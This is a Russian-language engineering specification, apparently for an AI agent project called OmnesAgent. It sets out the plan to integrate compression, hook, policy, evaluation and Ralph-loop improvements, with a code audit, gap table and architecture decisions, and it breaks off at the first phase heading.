# Спецификация: интеграция пакета `omnes-improvements` в OmnesAgent (синергии S1–S7)

> **Версия:** 1.1.0 (rev. 2: синергия S8/goose + ревизия рабочего дерева; на утверждение владельцем)
> **Дата:** 2026-12-12 (rev. 2 — вторая верификационная волна)
> **Источник:** `C:\Projects\omnes-improvements` —
> `docs/08-applicability-matrix.md` (матрица 8 инструментов × 3 проекта + 8 синергий S1–S8),
> `docs/09-roadmap.md` (волны P0/P1/P2), `docs/10-goose.md` (S8), `docs/integration/omnes-agent.md`
> (инженерная спека, блоки 1–6), `integration-kits/omnes-agent/` (скиллы, персоны, Node-инструменты),
> `vendor/MANIFEST.md`.
> **Методология подготовки:** ob2h MCP — AST-скан `project_scan` (инкрементально,
> 2026-12-12 08:02→08:15 и повторно 13:36, граф `ast_nodes=47 394`, `edges=113 654`, `god_nodes=18`),
> `project_report`, `project_impact` (Blast Radius: `CcrStore` → 🟢 LOW, `SecurityPolicy` → 🔴 HIGH),
> `project_graph_search`, `memory_search`; плюс прямой код-аудит каждого As-Is утверждения
> (пути и номера строк — ниже). **Rev. 2:** дополнительная верификация рабочего дерева
> (`git diff --stat`, grep-аудит новых символов) — §4.4.
> **Связанные документы:** [`PLAN_OB2H_INTEGRATION_V1.9.9_2026-11-14.md`](./PLAN_OB2H_INTEGRATION_V1.9.9_2026-11-14.md)
> (потребление ob2h Memory Lifecycle Pack, Ф7–Ф13 — отдельная линия работ),
> [`PLAN_EVAL_HARNESS_TEST_2026-11-25.md`](./PLAN_EVAL_HARNESS_TEST_2026-11-25.md) (Phase 0 eval-харнесс),
> [`openspec/changes/ob2h-v2-followup-rebrand/`](./openspec/changes/ob2h-v2-followup-rebrand/),
> [`.agents/rules/ob2h.md`](./.agents/rules/ob2h.md), [`CHANGELOG.md`](./CHANGELOG.md).

---

## 1. Контекст и мотивация

Пакет `omnes-improvements` проанализировал 8 upstream-инструментов и вывел **8 кросс-проектных
синергий** (S1–S8). Для OmnesAgent релевантны **S1, S2, S3, S5, S6, S7 и S8** (goose, Apache-2.0:
`StateMachine`, `ToolInspectionManager`, MOIM/`ThinkingRecovery`/`RepetitionInspector`,
InBand compaction, P2P ACP-роуминг — Блок 6 инженерной спеки). Проведённая ревизия
кода (ниже, §4) показывает: часть подсистем уже готова и требует **не переписывания, а достройки**
(`omnesagent-s1` уже подключён в 6 точках; `omnesagent-kag::bench` уже считает recall-all/any-hit;
в `omnesagent-api/src/hook.rs` уже есть модифицирующий hook-API). Реальные разрывы — узкие и
точечные, но с высоким мультипликатором: **необратимая потеря середины логов**, **слепой порог
сжатия**, **отсутствие Tier-2 гейта скиллов**, **отсутствие режима оптимизации Ralph**,
**inline-промпт в cross-CLI**, **отсутствие защиты build-файлов**.

**Мотивация в измеримых величинах (из источника):** SmartCrusher безвозвратно отбрасывает
середину логов (§4.2 G1); `omnesagent eval` пока не имеет Tier-3 (`--regrade`, судья большинством
голосов) и не реализует `live`-режим (§4.2 G8); Ralph не имеет `Optimize`-режима и не связывает
плато с внешним кросс-модельным ревьюером (§4.2 G6).

### 1.1. Карта «источник → подсистема OmnesAgent»

| # | Источник (`vendor/`) | Лицензия | Целевая подсистема OmnesAgent | Синергия |
|---|---|---|---|---|
| 01 | autoresearch | MIT | `omnesagent-ralph` (`loop_driver.rs`, `minimality.rs`) — режим `Optimize` | S2 |
| 02 | demolab | Apache-2.0 | `deep-research` скилл + параллельный fan-out (`multi_agent.rs`) | S4/S7 |
| 03 | gemini-skills | Apache-2.0 | `omnesagent-providers` (Interactions/Decisions API), `voice.rs`/`vad.rs` | S7 |
| 04 | agent-skills | MIT | `omnesagent-eval` (Tier-2/3), `SkillCreator`-гейт, 9 скиллов + 3 персоны | S3 |
| 05 | context-mode | **ELv2 — только clean-room** | `omnesagent-compression` (FTS5 `CcrStore`, `SmartCrusher`), `history_window.rs`, `policy.rs` | S1/S6 |
| 06 | graphify | Apache-2.0 | `omnesagent-kag` (rationale-узлы) + PreToolUse Graph-First Guard | S5 |
| 07 | gemini-cli | Apache-2.0 | активный `HookSystem`, `parseShell`, Build File Protection, `LlmJudgeGrader` | S3/S6 |
| 08 | goose | Apache-2.0 | `omnesagent-runtime` (`agent/turn/` → `Operation<S,E>`, MOIM, инспекторы тулзов, InBand), `omnesagent-channels` (`AcpServer` → P2P roaming) | S8 |

## 2. Термины

| Термин | Значение |
|---|---|
| **CCR** | Content Cache Retrieval — хранилище выгруженных из контекста фрагментов под хэшем |
| **Clean-room** | Перереализация алгоритма по документации без копирования кода (обязательно для ELv2 `context-mode`) |
| **Tier-1 / Tier-2 / Tier-3** | Валидация скиллов: lint frontmatter → CI-детектор коллизий (0$) → opt-in live/replay-эвалы |
| **Ralph Optimize** | Режим `omnesagent-ralph`: фиксированный бюджет итерации, `keep/discard/crash`, `results.tsv`, `git reset` |
| **Plato** | Стагнация цикла: одинаковый отпечаток падающих тестов на окне итераций (`is_plateau`) |
| **Floor-guard** | Запрет регрессии по clippy warnings / размеру / числу тестов / латентности перед коммитом |
| **Graph-First Guard** | Хук `BeforeTool`, подсказывающий обратиться к AST-графу до «слепого» grep |
| **Blast Radius** | Оценка радиуса изменений символа/файла по AST-графу (`project_impact`) |
| **MOIM** | Master Operation Injection Mechanism (`goose`): инъекция `agent_only` блока `<turn-context>` (время, округлённое до минуты — стабильный KV-кэш) и `<turn-budget>` в ход |
| **ThinkingRecovery** | Авто-продолжение thinking-only/truncated ходов (`goose`), до `MAX_THINKING_RECOVERY_ATTEMPTS = 2` |
| **ToolInspectionManager** | Единая цепочка pre-tool инспекторов (`goose`): Repetition → Egress → Security → Adversary → Permission |
| **InBand compaction** | Сжатие контекста внутри активной сессии с сохранением KV-кэша префикса (`goose`) |
| **Ralph Loop** | Цикл разработки по спеке `openspec/changes/<slug>/` через ob2h `ralph_start/ralph_context/ralph_iteration` с авто-вердиктом по тестам (ADR-K4) |

## 3. Цели и не-цели

**Цели:**
1. Устранить необратимые потери контекста при сжатии (S1) и сделать выгруженное **поисковым**.
2. Дать локальный дешёвый гейт качества скиллов и эвалов (S3) — Tier-2 офлайн, Tier-3 opt-in.
3. Разблокировать автономный контур: `Ralph Optimize` + связка плато → adversarial/cross-model ревью (S2).
4. Достроить host-контракт: активные хуки с заменой вывода, `parseShell`, Build File Protection (S6).
5. Устранить shell-инъекцию и хрупкость cross-CLI-вызовов (передача промпта через `stdin`) (S2).
6. Закрыть дрейф внешних API guardrail-скиллами и rationale-узлами графа (S5/S7).
7. Разложить монолит хода на композируемые операции и защитить агента от зацикливания tool-вызовов,
   egress-утечек и обрывов thinking-моделей (S8, goose).

**Не-цели (анти-паттерны из источника, §3 `docs/08-applicability-matrix.md`):**
- НЕ ставить `graphify` как второй граф-сервер рядом с ob2h v2.x (дублирование Tree-sitter/U-PPR).
- НЕ копировать ни строчки кода из `vendor/context-mode/` (ELv2) — только clean-room по `docs/algorithms.md`.
- НЕ заменять `omnesagent-compression` (`SqzDedup`/`McpSchema`/`AstCode`) на `context-mode` — только достроить.
- НЕ делать жёсткой зависимости от `gemini-cli` — обобщать до мульти-CLI адаптера.
- НЕ загружать все 26 скиллов `agent-skills` без Tier-2 collision-check (размывается маршрутизация).
- НЕ менять контракт MCP ob2h со стороны форка (форк только потребляет; см. спек v1.9.9).

## 4. As-Is (верифицировано 2026-12-12)

### 4.1. Точки сопряжения

| Компонент | Путь | Состояние As-Is |
|---|---|---|
| CCR-хранилище | [ccr_store.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-compression/src/ccr_store.rs#L22-L23) | In-memory `HashMap`; методы `new:28`, `store:35`, `retrieve:50`, `contains:65`, `clear:70`. Поиска по содержимому нет |
| Сжатие вывода | [smart_crusher.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-compression/src/smart_crusher.rs#L87-L108) | `compact_logs()` = head/tail (`max_log_lines/2`) + маркер `... [SmartCrusher: N log lines omitted] ...`; середина **не сохраняется** |
| JSON-ветка сжатия | [smart_crusher.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-compression/src/smart_crusher.rs#L55-L64) | Отброшенные элементы сохраняются в `CcrStore` (`self.ccr_store.store(...)`) — **логика offload уже есть, но только для JSON** |
| Точка вызова сжатия | [results_collect.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-runtime/src/agent/turn/results_collect.rs#L20-L21) | `GLOBAL_COMPRESSOR.compress_tool_output(...)` (:131-135) — единственный потребитель |
| Зависимости крейта | [omnesagent-compression/Cargo.toml](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-compression/Cargo.toml#L9-L17) | ✅ (uncommitted) `rusqlite` добавлен (workspace `0.37 bundled`) |
| CCR FTS-бэкенд | [ccr_fts.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-compression/src/ccr_fts.rs) | **Новый (uncommitted, Ф-I2 ✅):** `CcrFtsStore`/`CcrSearchHit`; SQLite WAL FTS5 (Porter unicode61 + Trigram), in-memory fallback; `CcrStore::search:165` (RRF) |
| CCR-инструменты | [ccr_tool.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-tools/src/ccr_tool.rs#L55-L145) | **Новые (uncommitted, Ф-I2 ✅):** `ccr_search:55`, `ccr_retrieve:138`; read-only; регистрация через `attribution.rs` (`CcrSearchTool`/`CcrRetrieveTool`) |
| Хук-API | [omnesagent-api/src/hook.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-api/src/hook.rs#L26-L119) | **Расширен (uncommitted, Ф-I4.1 ✅):** `SessionStartReason:26`, `HookAction::{Keep, ReplaceOutput(String)}:40-43`, `on_session_start_with_reason:70`, `before_model_resolve:80`, `before_tool_selection:91`, `after_tool_call_output:115 → HookAction`; дефолты возвращают `Keep`/pass-through — обратная совместимость сохранена |
| Хук-раннер | [hooks/runner.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-runtime/src/hooks/runner.rs#L16-L344) | **Обновлён (uncommitted, Ф-I4.2 🟡):** advisory-таймаут `HOOK_TIMEOUT = 2 c` (:16); run-методы новых событий (`run_before_tool_selection:250`, after-output-конвейер `:343-344`, `on_session_start_with_reason:140`); семантика сохранена (`Cancel` → fail-closed, таймаут/паника → advisory-лог). ⬜ нет декомпозиции Registry/Planner/Aggregator (единый `HookRunner:52`) и **вызовов из turn-пайплайна** |
| Встроенные хуки | [hooks/builtin/](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-runtime/src/hooks/builtin/) | Всего 2: `command_logger.rs`, `webhook_audit.rs`. Нет `HookPlanner`/`HookAggregator` |
| Policy Engine | [policy.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-config/src/policy.rs#L1002) | `split_unquoted_segments` учитывает кавычки и **heredoc** (:1007-1099); риск — по basename + подстрокам (`generic_segment_risk:2117`). `bash`/`sh` помечены High целиком (:2322) |
| Автономия | [autonomy.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-config/src/autonomy.rs#L19-L27) | `ReadOnly / Supervised / Full`. Констант `AUTO_EDIT`/`ASK_USER` в коде **нет**; решение в `authorize_tool_operation:3478` и `validate_command_execution_for_shell:2387` |
| Ralph-модули | [ralph/src/lib.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-ralph/src/lib.rs#L6-L21) | 16 модулей; **`optimize.rs` отсутствует** |
| Plato | [plateau.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-ralph/src/plateau.rs#L10-L40) | `compute_failure_fingerprint(failed_tests, exit_code)`, `is_plateau(fingerprints, window_size)` |
| Minimality | [minimality.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-ralph/src/minimality.rs#L18-L100) | `DeleteList`/`DeleteItem`, `CARVE_OUT_KEYWORDS`, `sanitize_carve_outs`, `apply`. **`loc_delta`/`Ponytail` как типов нет** |
| Мост ob2h | [bridge.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-ralph/src/bridge.rs#L308-L592) | `publish_after_archive`, `publish_debt`, `publish_lessons`, `recall_lessons`; MCP `ralph_start`/`ralph_iteration`; `kind="deferred"` для долгов; **`kind="gotcha"` отсутствует**; credential-guard `:93`, fail-open `:4-8` |
| Verdict | [verdict.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-ralph/src/verdict.rs#L11-L41) | `verified / failed / unconfirmed` (`auto_verdict`) |
| Cross-CLI | [gemini_cli.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-tools/src/gemini_cli.rs#L153-L154), [codex_cli.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-tools/src/codex_cli.rs#L43-L61), [opencode_cli.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-tools/src/opencode_cli.rs#L154) | Промпт — **inline** (`-p <prompt>` у gemini; позиционный аргумент у codex/opencode). `stream-json` не парсится. Единственное исключение: `claude_code.rs:193` (`--output-format json`) |
| Общий адаптер CLI | [coding_cli.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-tools/src/coding_cli.rs#L44-L134) | Есть `CodingCliCommand` + `CodingCliExecutor`, но **нет `ExternalCliKind`**; `agy`/`gemini-api` не поддержаны |
| Eval-грейдеры | [grader.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/grader.rs#L30-L48) | Трейт `Grader` + **единственная** реализация `ExpectationsGrader` (contains/regex/tools/max_tool_calls). `SkillRoutingGrader`/`LlmJudgeGrader` отсутствуют |
| Eval CLI | [commands/eval.rs](file:///c:/Projects/Omnes-agent/backend/src/commands/eval.rs#L8-L19) | `run(suite, mode)`, `OutputFormat::{Table,Json}`. Флагов `--regrade`/`--compare` нет; `trustworthy_evals` не упоминается |
| Live-режим eval | [eval/src/lib.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/lib.rs#L21-L29) | `Mode::{Replay,Live}`; `live` → `bail!("live mode is not implemented yet …")` |
| RunRecord | [record.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/record.rs#L6-L19) | In-memory; фикстуры — 3 файла в [`backend/evals/`](file:///c:/Projects/Omnes-agent/backend/evals/) |
| Eval-устойчивость | [case.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/case.rs#L103-L135), [report.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/report.rs), [runner.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-eval/src/runner.rs) | **Обновлено (uncommitted, вне Ф-I6):** `LoadedFixture`/`load_suite_lenient` — битая фикстура → падающий кейс вместо аборта сюиты; тайминги `Instant`; расширенный `SuiteReport`. Линия [`PLAN_EVAL_HARNESS_TEST_2026-11-25.md`](./PLAN_EVAL_HARNESS_TEST_2026-11-25.md). Tier-2/3 грейдеров по-прежнему нет |
| SkillCreator | [skills/creator.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-runtime/src/skills/creator.rs#L332-L463) | Дедуп по embedding-сходству (`is_duplicate:379`), `enforce_lru_limit:420`, `validate_slug:332`. **Гейта маршрутизации/коллизий нет** |
| KAG AST | [kag/src/ast/mod.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-kag/src/ast/mod.rs#L3635-L3677) | Комментарии **пропускаются**; узла `Rationale` нет |
| KAG bench | [kag/src/bench.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-kag/src/bench.rs#L53-L133) | Уже есть `recall_at_k`, `mrr`, `recall_all_at_k`, `any_hit_at_k`, `percentile`, `is_degradation`; `BenchSummary{recall5,recall10,mrr,p95_ms,recall_all5,any_hit5}` |
| System One (S1) | [s1/src/provider.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-s1/src/provider.rs#L10-L21), [contract.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-s1/src/contract.rs#L10-L101) | `SystemOne::decide(state, &[Question]) -> Vec<Answer>`; `Question::{Choice,Score,Noul}`; `Answer::{Choice,Score,Noul}`. Подключён в 6 местах (intent, gateway api, `history_trim`, `context_analyzer`, `classifier`, `memory_inject`). **В compression — не подключён** |
| Gemini-провайдер | [providers/src/gemini.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-providers/src/gemini.rs#L22-L40) | REST `v1beta :generateContent` (+CloudCode PA endpoint `:906`); Interactions API не используется |
| Голос | [channels/src/voice.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-channels/src/voice.rs#L12-L90), [api/src/vad.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-api/src/vad.rs#L6-L28) | `VoicePipeline` (фасад STT/TTS); VAD — трейт `Vad` + `VadEvent` + **`NoopVad`** (реальный VAD отсутствует) |
| Агент-скиллы репо | [.agents/](file:///c:/Projects/Omnes-agent/.agents/) | **Обновлено (uncommitted, Ф-I1 ✅):** 12 скиллов + 3 персоны (`personas/`), `tools/` (`validate-skills.js`, `run-evals.js`, программы autoresearch/ralph-optimize), `THIRD_PARTY_LICENSES/`, `evals/` |
| ACP-сервер | [acp_server.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-channels/src/orchestrator/acp_server.rs) | Есть (~254 КБ) — база для P2P-роуминга (Ф-I12). P2P-транспорта (iroh) нет |
| Монолит хода | [turn/mod.rs](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-runtime/src/agent/turn/mod.rs) | **~201 КБ** (оценка «>64 КБ» из roadmap подтверждена с запасом); декомпозиция `Operation<S,E>` отсутствует |
| Node-инструменты | — | `validate-skills.js`/`run-evals.js` в репозитории **отсутствуют**; Playwright/`qa_capture` для `frontend/web` **отсутствуют** |

### 4.2. Выявленные разрывы

| # | Разрыв | Evidence | Синергия | Волна |
|---|---|---|---|---|
| **G1** | Середина логов необратимо теряется: `compact_logs` не выгружает отброшенные строки в CCR | `smart_crusher.rs:87-108` | S1 | P0 |
| **G2** | `CcrStore` не пригоден к поиску: in-memory `HashMap`, только `retrieve(hash, offset, limit)` | `ccr_store.rs:22-70` | S1 | P0 |
| **G3** | ✅ **Закрыт (uncommitted):** `ccr_search`/`ccr_retrieve` зарегистрированы (read-only) | `ccr_tool.rs:55,138` | S1 | P0 |
| **G4** | Нет `LostBet`-трекера и адаптивных лимитов на сессию: пороги сжатия статичны | нет `LostBet`/`max_json_rows`-адаптации; `smart_crusher.rs:17` | S1 | P1 |
| **G5** | Нет ретроактивного окна истории (Hybrid Backward FIFO) и budgeted-greedy компакции | `turn/history_window.rs` — нет порогов `50k/30k` | S1 | P1 |
| **G6** | Ralph без режима `Optimize`: нет `readonly_paths`, `results.tsv`, `keep/discard/crash`, `git reset`; tie-break по `loc_delta` отсутствует | `ralph/src/lib.rs:6-21`; `minimality.rs` | S2 | P1 |
| **G7** | Плато не эскалируется: `is_plateau` не связан с fresh-context adversarial и cross-model ревьюером; промпт в CLI передаётся inline (риск инъекции/обрыва кавычек на Windows) | `plateau.rs:28-40`; `gemini_cli.rs:153-154` | S2 | P1 |
| **G8** | Tier-2/3 эвалов нет: отсутствуют `SkillRoutingGrader` (коллизии описаний), `LlmJudgeGrader` (majority voting), `--regrade`, `--compare`, `trustworthy_evals`; `live` не реализован (устойчивость загрузки сюит — lenient-фикстуры — уже добавлена отдельной eval-hardening линией) | `grader.rs:30-48`; `lib.rs:21-29`; `commands/eval.rs:8-19` | S3 | P0 |
| **G9** | `SkillCreator` пишет скиллы без гейта маршрутизации/коллизий (только embedding-дедуп) | `skills/creator.rs:379-463` | S3 | P1 |
| **G10** | 🟡 **Частично закрыт (uncommitted):** события `AfterTool(ReplaceOutput)`, `SessionStart(reason)`, `BeforeToolSelection`, `BeforeModelResolve` + таймаут 2 с + run-методы — есть; декомпозиция Registry/Planner/Aggregator и вызовы из turn-пайплайна — нет | `api/src/hook.rs:26-119`; `hooks/runner.rs:16-344` | S6 | P1 |
| **G11** | Нет защиты build-файлов: запись в `Cargo.toml`/`Cargo.lock`/`build.rs`/`Dockerfile`/`Makefile`/`.github/workflows/*`/`package.json`/`pubspec.yaml` не понижает режим до подтверждения | `policy.rs` (`generic_segment_risk:2117`, `authorize_tool_operation:3478`) | S6 | P1 |
| **G12** | `parseShell` не структурный для обёрток: `bash -c`, `sh -c`, `pwsh -Command` классифицируются целиком как High без разбора вложенной команды (heredoc и сегментация уже есть) | `policy.rs:1002,1007-1099,2385-2438` | S6 | P1 |
| **G13** | Узлы обоснований отсутствуют: doc-комментарии и `// SAFETY:` / `// WHY:` / `// ADR-NN` не становятся узлами графа (риск удаления workaround'ов) | `kag/src/ast/mod.rs:3635-3677` | S5 | P2 |
| **G14** | Дрейф внешних API не закрыт guardrail-скиллами: Gemini-провайдер на legacy REST, VAD — `NoopVad`, нет `omnes-providers-guard` | `providers/src/gemini.rs:22-40`; `api/src/vad.rs:21-28` | S7 | P2 |
| **G15** | Нет MOIM `<turn-context>`/`<turn-budget>`, `ThinkingRecovery` (thinking-only/truncated ходы не восстанавливаются) и `RepetitionInspector` (зацикливание tool calls) | grep `ThinkingRecovery\|RepetitionInspector` по `backend/crates/` — 0 | S8 | P0 |
| **G16** | Нет единой цепочки инспекторов тулзов (`ToolInspectionManager`: Repetition/Egress/Security/Adversary/Permission) и декларативного Open Plugins `hooks.json` | grep `ToolInspector` по `backend/crates/` — 0 | S8 | P1 |
| **G17** | Монолит `agent/turn/mod.rs` (~201 КБ); нет `StateMachine (Operation<S,E>)`, `CompactionMode::InBand`, `ContextRelevanceOperation` (Laya), `SubdirectoryHintOperation` | `turn/mod.rs` = 200 906 байт | S8 | P1 |
| **G18** | Нет декларативных review-чеков `.agents/checks/*.md`/`REVIEW.md`, `RetryConfig (SuccessCheck::Shell + on_failure)` и P2P-транспорта (iroh) поверх `AcpServer` | grep `SuccessCheck` — 0; `acp_server.rs` (~254 КБ) без P2P | S8 | P2 |

**Blast radius (ob2h `project_impact`, depth=2):**
- `CcrStore` → 🟢 **LOW** (1 зависимый узел; правки изолированы внутри compression + точка вызова в `results_collect.rs`).
- `SecurityPolicy` → 🔴 **HIGH** (`policy.rs` — файл-хаб God Node: `in`-связей нет, `out=994`-класс файлов; менять публичные сигнатуры нельзя без согласования интерфейса, обязателен полный прогон тестов `omnesagent-config`).

### 4.3. Расхождения с исходной спекой `omnes-improvements` (уточнения по коду)

1. **Хуки.** Источник утверждает «As-Is: только пассивные `CommandLogger`/`WebhookAudit`». Фактически
   в [`omnesagent-api/src/hook.rs`](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-api/src/hook.rs#L24-L79)
   уже есть **модифицирующий** hook-API (`before_tool_call` меняет имя+аргументы, `before_prompt_build`,
   `before_llm_call`, `on_message_*`). Разрыв узкий: нет событий `AfterTool(ReplaceOutput)` и
   `SessionStart(reason=Compact)`/`BeforeToolSelection`, нет планировщика/агрегатора и таймаута хука.
   *(Rev. 2: события и таймаут добавлены в рабочем дереве — uncommitted; остаётся wiring в пайплайн,
   см. §4.4 и Ф-I4.)*
2. **Policy.** Источник говорит «плоские regex». Фактически уже есть сегментация с учётом кавычек и
   **heredoc** (`split_unquoted_segments`, `policy.rs:1002`). Реальные пробелы — разбор обёрток
   `bash -c`/`pwsh -Command` и Build File Protection. Уровни автономии — `ReadOnly/Supervised/Full`;
   упоминаний `AUTO_EDIT`/`ASK_USER` в коде нет — формулировки критериев ниже переведены в термины проекта.
3. **Bench-метрики.** Источник относит recall-all/any-hit к отсутствующим; фактически
   [`omnesagent-kag::bench`](file:///c:/Projects/Omnes-agent/backend/crates/omnesagent-kag/src/bench.rs#L79-L90)
   уже их считает. Для OmnesAgent этот пункт закрыт (остаётся только у ob2h-близнеца).
4. **S1 (Laya).** Источник описывает API как `SystemOne::ask(Question::Score …)`. Фактически метод —
   `decide()`; варианты `Score`/`Noul` есть, и S1 уже подключён в 6 точках. Новым является только
   gate внутри конвейера сжатия.
5. **Tier-2 инструменты.** В репозитории нет `validate-skills.js`/`run-evals.js` — их нужно принести
   из `integration-kits/omnes-agent/tools/` в рамках Ф-I1.
   *(Rev. 2: принесены — uncommitted, см. §4.4.)*

### 4.4. Ревизия рабочего дерева (rev. 2, 2026-12-12)

Рабочее дерево содержит **незакоммиченную реализацию** частей Ф-I1/Ф-I2/Ф-I4 и отдельной
eval-hardening линии (+1747/−192 строк в 29 отслеживаемых файлах + 10 новых модулей:
`ccr_fts.rs`, `ccr_tool.rs`, `.agents/skills/*` (12), `.agents/personas/`, `tools/`, `evals/`,
`THIRD_PARTY_LICENSES/`). Верифицировано `git diff` + grep-аудитом + инкрементальным AST-сканом
ob2h (47 394 узла):

| Результат ревизии | Статус |
|---|---|
| Hook-контракт расширен (`ReplaceOutput`, `SessionStartReason`, `before_tool_selection`, `before_model_resolve`, `after_tool_call_output`; дефолты обратно совместимы) | **Ф-I4.1 ✅** (uncommitted) |
| Hook-раннер: таймаут 2 с + run-методы новых событий; декомпозиция Registry/Planner/Aggregator и wiring в `agent/turn` отсутствуют | **Ф-I4.2 🟡** |
| `parseShell`-обёртки (`shell_wrapper_payload:2146`, `command_risk_level_at_depth:2310`, depth-cap 8) и Build File Protection (`protect_build_files`, `needs_approval_for_args:257`, preset `yolo` — исключение) | **Ф-I4.4/I4.5 ✅** (uncommitted) |
| CCR: `ccr_fts.rs` (FTS5 Porter+Trigram, RRF `RRF_K=60`), offload логов в `smart_crusher`, тулы `ccr_search`/`ccr_retrieve` | **Ф-I2 ✅** (uncommitted) |
| Eval-hardening: lenient-загрузка фикстур, тайминги, расширенный отчёт | вне фаз (линия `PLAN_EVAL_HARNESS_TEST_2026-11-25.md`) |
| LostBet / Backward FIFO / budgeted greedy / S1-гейт; `optimize.rs`; Tier-2/3 грейдеры; rationale-узлы; VAD; MOIM/`ThinkingRecovery`/`RepetitionInspector`; StateMachine; checks/P2P | **не начаты** (G4, G5, G6, G8, G13, G14, G15–G18) |

Все изменения **не закоммичены** — перед стартом ralph-ранов требуется декомпозиция на коммиты
(предложение — Приложение D; решение — §11, вопрос 6).

## 5. Архитектурные решения (форковые ADR, продолжают O1–O11)

### ADR-I1. Выгруженный контент обязан быть находимым
Сжатие допустимо только с offload в CCR **и** поиском по нему. Любой маркер усечения обязан нести
хэш и рецепт поиска: `<<ccr:{hash} {omitted}_lines_offloaded; use ccr_search("{hash}", query)>>`.
Обратная полярность: `SmartCrusher::compact_logs` получает ту же гарантию, что уже имеет JSON-ветка.

### ADR-I2. Поиск — только clean-room на `rusqlite`
`context-mode` (ELv2) копировать запрещено. Реализация — SQLite WAL + FTS5 (`porter unicode61` +
`trigram`) на уже присутствующем в workspace `rusqlite 0.37` (`bundled`). Никаких новых внешних
крейтов (правило `backend/AGENTS.md`: без тяжёлых зависимостей «ради удобства»).

### ADR-I3. Ретроактивность вместо проактивного усечения
Сначала сохраняем и индексируем, потом усекаем; усечение по истории — только за окном защиты
(`protection_threshold_tokens`), с обязательной выгрузкой старого в CCR (`Hybrid Backward FIFO`).

### ADR-I4. Гейт скиллов — детерминированный и офлайновый
Tier-2 (`SkillRoutingGrader` + коллизии описаний) обязан работать **без сети** и **без LLM**, потому
что гейтит самопишущиеся скиллы (`SkillCreator`) и CI. Семантический rerank через `omnesagent-s1` —
опционален и оффлайновый.

### ADR-I5. Промпт во внешний CLI — только через `stdin`
Inline-передача (`-p "<artifact>"`) запрещена: shell-инъекция и обрыв кавычек на Windows.
Обобщение до `ExternalCliKind` не вводит жёсткой зависимости от `gemini-cli`.

### ADR-I6. Build-файлы — граница доверия
Запись в артефакты сборки понижает автономность до подтверждения (аналог Build File Protection);
флаг `risk_profile.protect_build_files` (default `true`) применяется в `ApprovalManager`
поверх уровней `ReadOnly/Supervised/Full` (preset `yolo` — единственное исключение, `false`).
`parseShell` обязан разбирать обёртки, а не помечать их High целиком.

### ADR-I7. Единственный AST-граф — ob2h + `omnesagent-kag`
Второй граф-сервер (`graphify`) не ставится. `omnesagent-kag` лишь получает rationale-узлы;
формулировка узлов синхронизируется с ob2h (внешний слой — ob2h, ADR-O1/O3 из спеки v1.9.9).

### ADR-I7.1. Gemini остаётся на REST-пути (owner-gated)
Текущий `omnesagent-providers/src/gemini.rs` (`BASE_URL = .../v1beta`, `{model}:generateContent`)
**не переписывается** на Interactions API / thought signatures без явного решения владельца:
REST-путь — единственная проверенная рабочая поверхность Gemini, а его замена — внешне-поверхностное
изменение с риском простоя. Дрейф закрывается барьером `omnes-providers-guard` (SKILL.md +
`references/migration.md`), который обязывает сверять endpoint/model/SDK по актуальной документации
до правок wire-кода и обновлять справку/`catalog.rs`/`pricing.rs` при миграции (справка уже содержит
запись Gemini). Любая миграция — отдельным PR с обновлением migration-таблицы и ADR.

### ADR-I8. Синергия Ralph ↔ ob2h — это findings, а не второй источник правды
Отброшенные гипотезы публикуются как `kind="gotcha"` (сейчас только `"deferred"` для долгов);
клиентских «готик»-таблиц в форке не создаётся.

### ADR-I8.2. Graph-First Guard остаётся opt-in (owner-gated)
Хук `GraphFirstGuardHook` (soft-nudge cap 5, сброс на `Compact`, опциональный `strict`) **не**
включается по умолчанию: `hooks.builtin.graph_first_guard.enabled = false`. Он меняет поведение
модели (вставляет nudge до «слепого» grep) и наблюдается на живых сессиях, поэтому включение —
осознанное решение оператора на конкретном окружении, а не дефолт репозитория. Промоушен дефолта —
отдельным изменением после сбора лог-подтверждений на реальных сессиях; `strict`-режим (fail-closed)
остаётся за отдельным флагом. `/rewind` и shadow-checkpointing также остаются opt-in по той же логике
(`hooks.builtin.shadow_checkpoint.enabled = false`).

## 6. Фазы

Приоритеты: P0 — разблокировщики и быстрый измеримый эффект; P1 — глубокие синергии; P2 — автономная
калибровка и продвинутая интеграция. Оценки — фокусные дни.

### Ф-I1 — Tier-2 гейт скиллов, персоны, guardrail-скиллы (P0, S3/S7)

